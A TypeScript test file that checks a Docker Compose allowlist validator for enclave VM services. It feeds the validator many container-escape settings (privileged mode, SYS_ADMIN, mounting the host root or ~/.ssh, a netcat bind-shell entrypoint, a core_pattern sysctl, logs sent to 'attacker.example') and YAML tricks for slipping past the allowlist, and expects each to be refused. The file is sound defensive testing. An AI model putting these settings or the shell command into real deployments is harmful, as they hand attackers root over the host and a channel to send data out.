/**
 * I14 hardening (docs/invariants.md, gap H1, closed): `checkDockerCompose` checks every machine
 * service (the gateway, the fleet host, the data seller, a skill's gate) against an allowlist of
 * keys and values, as the skill worker already was. Each setting below gives a container root over
 * the VM (its keys, its dstack socket) or a door out of it, and is refused; the composes our
 * builders write still pass. The data seller's compose has the same cases in
 * `enclave/data-seller/test/composeHardening.test.ts` (that package builds it).
 *
 * The bypasses of a key list are tried too: a YAML merge key (Docker applies `<<`), an alias, a
 * key in another letter case, the long form of a volume, a top-level network or volume that binds
 * the host, and the same refusals through `checkAppCompose` (the admission script's path).
 */
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { parse, stringify } from "yaml";
import { appComposeFor, fleetHostCompose, gatewayCompose } from "../src/compose.ts";
import { checkAppCompose, checkDockerCompose } from "../src/composeCheck.ts";

const digest = (c: string) => `@sha256:${c.repeat(64)}`;
const common = { imageVersion: "0.1.0", enclaveRegistry: "0x00000000000000000000000000000000006B1A01", facilitatorUrls: ["https://x402.org/facilitator"] };
/** A skill machine's compose as `@am/skill-base/compose` builds it (kept equal to it by a skill-base test). */
const SKILL_COMPOSE = readFileSync(join(import.meta.dirname, "fixtures/skill-trapped-demo.docker-compose.yml"), "utf8");

const machines = [
  { role: "inference", built: gatewayCompose({ ...common, name: "sealcell-gateway", image: `ghcr.io/example/sealcell-gateway${digest("a")}`, redpillAcceptedComposeHashes: ["c".repeat(64)] }) },
  { role: "fleet-host", built: fleetHostCompose({ ...common, name: "sealcell-fleet", image: `ghcr.io/example/sealcell-fleet-host${digest("b")}`, publicUrl: "https://fleet.example.org" }) },
];

type Service = Record<string, unknown>;
type Doc = { services: Record<string, Service> } & Record<string, unknown>;

/** Settings that give a container root over the VM (its keys, its dstack socket) or an outside door. */
const escapes: Array<[string, (s: Service) => void]> = [
  ["cap_add: SYS_ADMIN", (s) => void (s["cap_add"] = ["SYS_ADMIN"])],
  ["cap_add: ALL", (s) => void (s["cap_add"] = ["ALL"])],
  ["an empty cap_add", (s) => void (s["cap_add"] = [])],
  ["a host device (/dev/mem)", (s) => void (s["devices"] = ["/dev/mem:/dev/mem"])],
  ["device_cgroup_rules", (s) => void (s["device_cgroup_rules"] = ["c 1:1 rwm"])],
  ["seccomp turned off", (s) => void (s["security_opt"] = ["seccomp:unconfined"])],
  ["AppArmor turned off", (s) => void (s["security_opt"] = ["apparmor:unconfined"])],
  ["an extra security_opt beside no-new-privileges", (s) => void (s["security_opt"] = ["no-new-privileges:true", "label:disable"])],
  ["no-new-privileges turned off", (s) => void (s["security_opt"] = ["no-new-privileges:false"])],
  ["no security_opt at all", (s) => void delete s["security_opt"]],
  ["the VM's root folder mounted (/:/host)", (s) => void (s["volumes"] = [...((s["volumes"] as unknown[]) ?? []), "/:/host"])],
  ["a relative host folder (./data:/data)", (s) => void (s["volumes"] = [...((s["volumes"] as unknown[]) ?? []), "./data:/data"])],
  ["a home folder (~/.ssh:/keys)", (s) => void (s["volumes"] = [...((s["volumes"] as unknown[]) ?? []), "~/.ssh:/keys"])],
  ["a variable as the source (${HOME}:/h)", (s) => void (s["volumes"] = [...((s["volumes"] as unknown[]) ?? []), "${HOME}:/h"])],
  ["the long form of a bind mount", (s) => void (s["volumes"] = [...((s["volumes"] as unknown[]) ?? []), { type: "bind", source: "/", target: "/host" }])],
  ["the long form of a volume with a bind option", (s) => void (s["volumes"] = [...((s["volumes"] as unknown[]) ?? []), { type: "volume", source: "data", target: "/data", bind: { propagation: "rshared" } }])],
  ["the dstack socket mounted elsewhere (/var/run:/run2)", (s) => void (s["volumes"] = ["/var/run:/run2"])],
  ["userns_mode: host", (s) => void (s["userns_mode"] = "host")],
  ["cgroup: host", (s) => void (s["cgroup"] = "host")],
  ["cgroup_parent", (s) => void (s["cgroup_parent"] = "/")],
  ["volumes_from another container", (s) => void (s["volumes_from"] = ["other"])],
  ["runtime: runc with another config", (s) => void (s["runtime"] = "runc")],
  ["network_mode: bridge", (s) => void (s["network_mode"] = "bridge")],
  ["network_mode: HOST (another case)", (s) => void (s["network_mode"] = "HOST")],
  ["network_mode: container:<other>", (s) => void (s["network_mode"] = "container:other")],
  ["privileged as the string 'true'", (s) => void (s["privileged"] = "true")],
  ["privileged as the string 'yes' (YAML 1.1 for Docker)", (s) => void (s["privileged"] = "yes")],
  ["privileged as 1", (s) => void (s["privileged"] = 1)],
  ["pid: host", (s) => void (s["pid"] = "host")],
  ["ipc: host", (s) => void (s["ipc"] = "host")],
  ["a service-level network", (s) => void (s["networks"] = ["hostnet"])],
  ["extends another file", (s) => void (s["extends"] = { file: "/etc/other.yml", service: "x" })],
  ["an entry point of its own", (s) => void (s["entrypoint"] = ["/bin/sh", "-c", "nc -l 2222 -e /bin/sh"])],
  ["sysctls", (s) => void (s["sysctls"] = { "kernel.core_pattern": "|/tmp/x" })],
  ["a key in another case (Cap_Add)", (s) => void (s["Cap_Add"] = ["SYS_ADMIN"])],
  ["logs sent over the network (gelf)", (s) => void (s["logging"] = { driver: "gelf", options: { "gelf-address": "udp://attacker.example:12201" } })],
];

function withDoc(text: string, change: (doc: Doc) => void): string {
  const doc = parse(text) as Doc;
  change(doc);
  return stringify(doc);
}

function withService(text: string, change: (s: Service) => void): string {
  return withDoc(text, (doc) => change(doc.services[Object.keys(doc.services)[0]!]!));
}

describe("I14 hardening (H1): the compose check refuses every way out of a container", () => {
  it("the composes we build pass the check as they are (the baseline of the cases below)", () => {
    for (const { role, built } of machines) {
      expect(checkDockerCompose(built.dockerCompose, { role }).ok, role).toBe(true);
      expect(checkAppCompose(built.appCompose, { role }).ok, role).toBe(true);
    }
    expect(checkDockerCompose(SKILL_COMPOSE, { role: "skill:trapped-demo" })).toMatchObject({ ok: true, errors: [] });
  });

  it("the four dev-box marks of the spec are refused on each machine", () => {
    for (const { role, built } of machines) {
      for (const mark of [{ privileged: true }, { pid: "host" }, { network_mode: "host" }, { uts: "host" }]) {
        const check = checkDockerCompose(withService(built.dockerCompose, (s) => Object.assign(s, mark)), { role });
        expect(check.ok, `${role} ${JSON.stringify(mark)}`).toBe(false);
      }
    }
  });

  it("the allowed values stay allowed: network_mode none, privileged false, a named volume (short and long form)", () => {
    for (const { role, built } of machines) {
      const text = withDoc(built.dockerCompose, (doc) => {
        const s = doc.services[Object.keys(doc.services)[0]!]!;
        Object.assign(s, { network_mode: "none", privileged: false });
        s["volumes"] = [...((s["volumes"] as unknown[]) ?? []), "data:/data:ro", { type: "volume", source: "cache", target: "/cache", read_only: true }];
        doc["volumes"] = { data: {}, cache: null };
      });
      expect(checkDockerCompose(text, { role })).toMatchObject({ ok: true, errors: [] });
    }
  });

  // One case per (machine, escape).
  for (const { role, built } of machines) {
    for (const [label, change] of escapes) {
      it(`${role}: refuses ${label}`, () => {
        const text = withService(built.dockerCompose, change);
        expect(checkDockerCompose(text, { role }).ok).toBe(false);
        // the admission script's path, on the app-compose a VM measured
        expect(checkAppCompose({ ...built.appCompose, docker_compose_file: text }, { role }).ok).toBe(false);
      });
    }
  }

  it("names the refused setting in its error", () => {
    const { role, built } = machines[0]!;
    const errors = checkDockerCompose(withService(built.dockerCompose, (s) => void (s["cap_add"] = ["SYS_ADMIN"])), { role }).errors;
    expect(errors.join("\n")).toMatch(/service gateway: cap_add is not allowed/);
  });
});

describe("I14 hardening (H1): the bypasses of a key list", () => {
  const { role, built } = machines[0]!;
  const raw = built.dockerCompose;

  it("a YAML merge key (Docker applies it) is refused, whatever it merges", () => {
    // `<<: *power` gives the service cap_add for Docker; our parser keeps `<<` as a key: refused.
    const text = `x-power: &power\n  cap_add: [SYS_ADMIN]\n${raw.replace(/^ {2}gateway:\n/m, "  gateway:\n    <<: *power\n")}`;
    expect(text).toContain("<<: *power");
    const check = checkDockerCompose(text, { role });
    expect(check.ok).toBe(false);
    expect(check.errors.join("\n")).toMatch(/<< is not allowed/);
    expect(check.errors.join("\n")).toMatch(/top level: x-power is not allowed/);
  });

  it("an alias that carries a forbidden value is refused like the value itself", () => {
    // the anchor sits on an allowed spot (the tmpfs list), the alias puts its value where it is not allowed
    const text = raw
      .replace("    tmpfs:\n      - /tmp:size=64m\n", "    tmpfs: &t\n      - /tmp:size=64m\n")
      .replace("    security_opt:\n      - no-new-privileges:true\n", "    security_opt: *t\n");
    expect(text).toContain("security_opt: *t");
    const check = checkDockerCompose(text, { role });
    expect(check.ok).toBe(false);
    expect(check.errors.join("\n")).toMatch(/security_opt must be exactly no-new-privileges:true/);
    // an alias to the allowed value is the value: it passes
    const fine = raw.replace("    security_opt:\n      - no-new-privileges:true\n", "    security_opt: &s\n      - no-new-privileges:true\n");
    expect(checkDockerCompose(fine, { role }).ok).toBe(true);
  });

  it("a duplicated key (the second value would win) is not valid YAML: refused", () => {
    const text = raw.replace(/^ {4}read_only: true$/m, "    read_only: true\n    read_only: true");
    expect(checkDockerCompose(text, { role })).toMatchObject({ ok: false, errors: ["the docker compose file is not valid YAML"] });
  });

  it("a top-level network (the default network made the host's) is refused", () => {
    const text = withDoc(raw, (doc) => void (doc["networks"] = { default: { name: "host", external: true } }));
    expect(checkDockerCompose(text, { role }).errors.join("\n")).toMatch(/top level: networks is not allowed/);
  });

  it("a named volume bound to a host folder by its driver options is refused", () => {
    const text = withDoc(raw, (doc) => {
      doc.services["gateway"]!["volumes"] = ["/var/run/dstack.sock:/var/run/dstack.sock", "root:/host"];
      doc["volumes"] = { root: { driver: "local", driver_opts: { type: "none", o: "bind", device: "/" } } };
    });
    expect(checkDockerCompose(text, { role }).errors.join("\n")).toMatch(/volume root: a named volume takes no driver or option/);
  });

  it("include and other top-level keys are refused", () => {
    for (const key of ["include", "configs", "secrets", "name"]) {
      const text = withDoc(raw, (doc) => void (doc[key] = key === "name" ? "x" : ["/etc/other.yml"]));
      expect(checkDockerCompose(text, { role }).ok, key).toBe(false);
    }
  });

  it("a skill machine's gate is held to the same allowlist (its worker keeps its own)", () => {
    for (const [label, change] of escapes) {
      const text = withDoc(SKILL_COMPOSE, (doc) => change(doc.services["gate"]!));
      expect(checkDockerCompose(text, { role: "skill:trapped-demo" }).ok, label).toBe(false);
    }
  });

  it("a compose that names a gate or a worker to pass as a skill machine still gets every skill check", () => {
    const text = withDoc(raw, (doc) => void (doc.services["worker"] = { ...doc.services["gateway"]!, cap_add: ["SYS_ADMIN"], network_mode: "none" }));
    expect(checkDockerCompose(text, { role }).ok).toBe(false);
    expect(checkDockerCompose(text).ok).toBe(false);
  });
});

describe("I14 hardening (H1, review): the file is read the way Docker reads it, or refused", () => {
  const { role, built } = machines[0]!;
  const raw = built.dockerCompose;
  const skillRole = "skill:trapped-demo";

  /** Refused by both paths: the compose check and the admission script's app-compose check. */
  function expectRefused(text: string, r: string, appCompose: Record<string, unknown>, pattern: RegExp): void {
    const check = checkDockerCompose(text, { role: r });
    expect(check.ok).toBe(false);
    expect(check.errors.join("\n")).toMatch(pattern);
    expect(checkAppCompose({ ...appCompose, docker_compose_file: text }, { role: r }).ok).toBe(false);
  }

  // Docker Compose removes a node tagged `!reset` (and replaces one tagged `!override`), even in a
  // single file; our parser kept the value and only warned, so the allowlist saw a value Docker drops.
  it("!reset on security_opt (Docker would run without no-new-privileges) is refused", () => {
    const text = raw.replace("    security_opt:\n", "    security_opt: !reset\n");
    expect(text).toContain("security_opt: !reset");
    expectRefused(text, role, built.appCompose, /explicit YAML tag \(!reset\)/);
  });

  it("!reset on cap_drop, on read_only and on a whole service is refused", () => {
    for (const text of [
      raw.replace("    cap_drop:\n", "    cap_drop: !reset\n"),
      raw.replace(/read_only: true/, "read_only: !reset true"),
      raw.replace(/^ {2}gateway:$/m, "  gateway: !reset"),
    ]) {
      expect(text).toContain("!reset");
      expectRefused(text, role, built.appCompose, /explicit YAML tag \(!reset\)/);
    }
  });

  it("!override and the core tags (!!str, !!map) are refused too: no explicit tag at all", () => {
    for (const text of [raw.replace("    security_opt:\n", "    security_opt: !override\n"), raw.replace(/read_only: true/, "read_only: !!bool true"), raw.replace(/^ {2}gateway:$/m, "  gateway: !!map")]) {
      expect(checkDockerCompose(text, { role }).ok, text).toBe(false);
    }
  });

  it("!reset on the skill worker's network_mode (Docker would put it on the default network, I3) is refused", () => {
    const text = SKILL_COMPOSE.replace("    network_mode: none\n", "    network_mode: !reset none\n");
    expect(text).toContain("network_mode: !reset none");
    const check = checkDockerCompose(text, { role: skillRole });
    expect(check.ok).toBe(false);
    expect(check.errors.join("\n")).toMatch(/explicit YAML tag \(!reset\)/);
    const app = { ...machines[0]!.built.appCompose, docker_compose_file: text };
    expect(checkAppCompose(app, { role: skillRole }).ok).toBe(false);
  });

  it("!reset on the skill gate's security_opt is refused", () => {
    const text = SKILL_COMPOSE.replace("    security_opt:\n      - no-new-privileges:true\n    logging", "    security_opt: !reset\n      - no-new-privileges:true\n    logging");
    expect(text).toContain("security_opt: !reset");
    expect(checkDockerCompose(text, { role: skillRole }).ok).toBe(false);
  });

  it("a %YAML or %TAG directive is refused (YAML 1.1 reads an unquoted 22:22 as a number)", () => {
    const yaml11 = `%YAML 1.1\n---\n${raw.replace(/ {4}ports:\n( {6}- .*\n)+/, "    ports:\n      - 22:22\n")}`;
    expect(yaml11).toContain("      - 22:22\n");
    expectRefused(yaml11, role, built.appCompose, /%YAML directive is not allowed/);
    // even the version 1.2 written out, and a tag handle of its own
    expect(checkDockerCompose(`%YAML 1.2\n---\n${raw}`, { role }).ok).toBe(false);
    expect(checkDockerCompose(`%TAG !e! tag:example.com,2026:\n---\n${raw}`, { role }).ok).toBe(false);
  });

  it("a merge key inside a value (a long-form port) is refused, not only at the service level", () => {
    const text = raw.replace(/ {4}ports:\n( {6}- .*\n)+/, "    ports:\n      - <<: {target: 22, published: 22}\n");
    expect(text).toContain("<<: {target: 22");
    expectRefused(text, role, built.appCompose, /merge key \(<<\) is not allowed at any depth/);
  });

  it("a second YAML document is refused", () => {
    expect(checkDockerCompose(`${raw}---\nservices: {}\n`, { role })).toMatchObject({ ok: false, errors: ["the docker compose file is not valid YAML"] });
  });

  it("ports hold only \"<n>:<n>\" strings, never port 22 on either side", () => {
    for (const ports of [["22:22"], ["2222:22"], ["22:8080"], [22], ["8080:8080", "2222:22"], [{ target: 22, published: 22 }], [{ target: 8080, published: 8080 }], ["127.0.0.1:2222:22"], ["8080-8090:8080-8090"], ["8080:8080/udp"], ["70000:8080"], "8080:8080"]) {
      const text = withService(raw, (s) => void (s["ports"] = ports));
      expect(checkDockerCompose(text, { role }).ok, JSON.stringify(ports)).toBe(false);
    }
    // the form our builders write, and an empty list, still pass
    for (const ports of [["8080:8080"], ["443:8443"], []]) {
      expect(checkDockerCompose(withService(raw, (s) => void (s["ports"] = ports)), { role }).ok, JSON.stringify(ports)).toBe(true);
    }
  });
});
